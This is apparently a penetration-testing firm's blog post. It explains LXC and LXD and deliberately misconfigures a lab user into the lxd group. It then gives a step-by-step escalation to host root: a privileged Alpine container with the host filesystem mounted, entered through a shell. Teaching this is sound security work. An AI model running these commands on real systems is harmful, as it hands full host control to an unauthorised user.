This blog will explore the world of Linux Containers (LXD/LXC) and their inner workings. Additionally, we’ll provide a comprehensive guide on configuring a container for testing purposes, including what to do when things go wrong. Most importantly, we will also show how cybercriminals could exploit misconfigured containers to gain system privileges, highlighting the critical need for container security. 
 
This blog post will cover the following topics:
  
> * Overview of Lxc and Lxd
  
> * Difference between Lxc and Lxd
  
> * Configuration of Lxd
  
> * Misconfiguring Lxd privileges
  
> * How to exploit a misconfigured container?
 
# **LXC**
 
LXC, or Linux Containers, is a Linux operating system-level virtualization technique. It facilitates running multiple independent Linux systems, called containers, on a single host machine. Each container operates in isolation and has its memory, network resources, and file systems. The containers’ applications perceived themselves as running on a stand-alone physical machine.
 
LXC offers an effective and efficient method to operate many Linux instances on one host with minimal degradation and low overhead. It is popular for deploying applications, system testing, development setups, and constructing cloud-based infrastructures.
  
LXC is supported by the Linux kernel and can be managed using various tools, including the LXC command-line interface (CLI) and different graphical interfaces. It provides a flexible and modular architecture that allows users to customize their containers based on their specific needs and requirements.
 
## **LXD**
 
LXD, short for Linux Container Daemon, is a container hypervisor that allows for managing LXC containers through a user-friendly interface. It utilizes LXC technology and enables the creation of system containers. LXD is optimized to work on Ubuntu and other Linux distributions supporting snap packages.
 
LXD allows users to create, manage, and execute containers through a REST API and a command-line interface. The REST API allows for the programmatic management of containers, while the command-line interface provides an efficient way to interact with containers directly from the terminal.
  
LXD is recognized for its ability to scale and various security features that prevent the containers from being compromised by malicious attackers. It offers high-tech security options such as AppArmor and SELinux to isolate containers and hosts. Moreover, LXD provides support for the live migration of containers between hosts, thus enabling hassle-free relocation of workloads to different environments.
  
Overall, LXD is a powerful tool for managing Linux containers, simplifying containerization and enabling users to run applications securely and efficiently. 

## **Difference between LXC and LXD**
  
LXC (Linux Containers) and LXD (Linux Container Daemon) are both technologies used for containerization in Linux, but there are some differences between the two:
  
> * LXC is a user space interface for the Linux kernel’s container features, while LXD is a daemon that provides a RESTful API to manage LXC containers.
  
> * LXC is primarily designed to create and manage lightweight system containers, while LXD provides a complete container management solution that includes features like live migration, clustering, and storage management.
  
> * LXD also provides a more user-friendly command-line interface and web-based graphical interface for managing containers, while LXC relies on command-line tools for management. 
 
> * LXD is a higher-level abstraction of LXC, adding features like container image management, snapshotting, and network management on top of LXC’s core functionality. 
 
In summary, while LXC provides the core containerization functionality in Linux, LXD builds on top of it to provide a complete container management solution with additional features and a more user-friendly interface. 

### **Configurating LxD**
 
Now let us go through the steps to install and configure the LXD container in our system.
  
First, we use the ‘apt’ tool to install lxd and other dependencies.
 
`apt install lxd`

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/02fa8084-d034-40b4-a97c-47bdff763cb5)

`apt install zfsutils-linux`  

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/ba37768b-73af-4ca1-a527-d7f892ee1a67)

Once the container and its dependencies have been installed, we can initiate the lxd container daemon by utilizing the ‘systemctl’ command.
 
`systemctl start lxd`

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/cd2bd1b3-6e4d-41eb-b321-b32cc0468531)

## **Misconfiguring LXD Privileges**
 
To misconfigure the container, let us create a low-privileged user ‘pentest’ and give thempermission to manage the lxd containers.
  
> * We can create a user by the ‘useradd’ command. The command ‘-p ‘attribute is for the password, ‘-s’ for shell and ‘-m’ to create the user’s directory to be the same as the user name.
 
`useradd -p ‘Password1’ -s ‘/bin/bash’ -m pentest` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/8cf69ad5-a0a5-4a27-8d3c-6b7d276b674b)

> * After creating the user, we can use ‘usermod’ to add the user to the lxd group. This action will give the user ‘pentest’ permission to manage the containers.
 
`usermod --append --groups lxd pentest`

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/de42edf1-8a43-4ade-905b-7412471555c9)

> * We can also create a root.txt file in the root directory to verify the exploit by reading the file.
 
`echo ‘We Got Root’ > root.txt` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/0a06b08b-9262-4b41-9142-22440dd258b4)

> * The screenshot below shows that user pentest is now a member of the lxd group

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/0056cf65-602b-4222-aec7-3281cd1d2a0c)

Now, with the help of this misconfiguration, we can exploit the system and get a privileged user shell. 

## **Exploiting the Misconfigured Container** 

Our first step is to configure a new storage pool. For that, we can use the lxd init command.
 
`lxd init` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/996a74f5-c822-492e-9a2d-91dd644478c9)

We can also check the storage pool we created using the lxc command.
 
`lxc storage list` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/ba77f79e-4a02-4cc7-ac4e-28b008905ab8)

After creating the storage pool, we need any compiled image for the lxd container, which could be downloaded from GitHub.
  
In our scenario, the host machine has internet access, but if not, the attacker could generate their own compiled image for lxd and transfer it to the host machine.  

Let us download the ‘[lxd-alpine-builde](https://github.com/saghul/lxd-alpine-builder)r’ and build the image.
 
`git clone https://github.com/saghul/lxd-alpine-builder.git`

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/14212349-232d-430f-abd5-35b7c677832a)

`cd lxd-alpine-builder/ `

`./build-alpine` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/cc2ee4d4-3717-4b94-be2f-4a20feebcd17)

After running the above commands, we have compiled an image for the lxd container. Now we need to import the compiled image to the container. 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/9b58f2b2-5a5a-43d4-accf-6282cb23a33e)

We can use lxc to import the image to the container. Here we are naming the alpine image as ‘Myimage.’
 
`lxc image import ./ alpine-v3.17-x86_64-20230302_1107.tar.gz --alias MyImage` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/8cb75d0e-974b-4a22-91a7-ab9193b251db)

`lxc image list` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/4dc7f490-83a8-485d-aecd-d8c05e723db9)

Our compiled image is imported into the container. Now we run some lxc commands to configure the privilege for our compiled image.
  
We need to create a container using an imported image (MyImage). In order to do that, we need to create an instance of a container image (named RedFox); after that, we can assign security privileges to the created instance. 

`lxc init MyImage RedFox -c security.privileged=true` 

Mount the host machine’s root directory ( / ) as an alias (HostDir) to the lxd container at the’/mnt/’ path
 
`lxc config device add RedFox HostDir disk source=/ path=/mnt/root recursive=true`
 
Start the container
 
`lxc start RedFox` 

Get a shell to the lxd container.
 
`lxc exec RedFox /bin/sh`
 
Check the integritiy of lxd container
 
`id` 

`Hostname` 
 
We got access to our lxd container, and in the above status, we mounted the host machine’s root directory (/) to the /mnt/ folder of the container. Once inside the container, we can navigate to the /mnt/root to see all resources from the host machine.
  
We can access the root.txt file created earlier, thus confirming root access.
 
`# cd /mnt/root/root` 

`# ls` 

![image](https://github.com/Redfox-Secuirty/Misconfigured-Linux-Containers/assets/173128884/501865d4-570d-4df0-9ad1-9cdb6f8ebde5)

This blog discussed how a simple misconfiguration on the lxd container allows an attacker to compromise the entire system and get a root shell on the host machine. 

By partnering with Redfox Security, you’ll get the best security and technical skills to execute a practical and thorough penetration test. Our offensive security experts have years of experience assisting organizations in protecting their digital assets through [penetration testing services](https://redfoxsec.com/services/). To schedule a call with one of our technical specialists, call 1-800-917-0850 now.

[Redfox Security](https://redfoxsec.com/) is a diverse network of expert security consultants with a global mindset and a collaborative culture. We proudly deliver robust security solutions with a combination of data-driven, research-based, and manual testing methodologies.

“Join us on our journey of growth and development by signing up for our comprehensive [courses](https://training.redfoxsec.com/).”

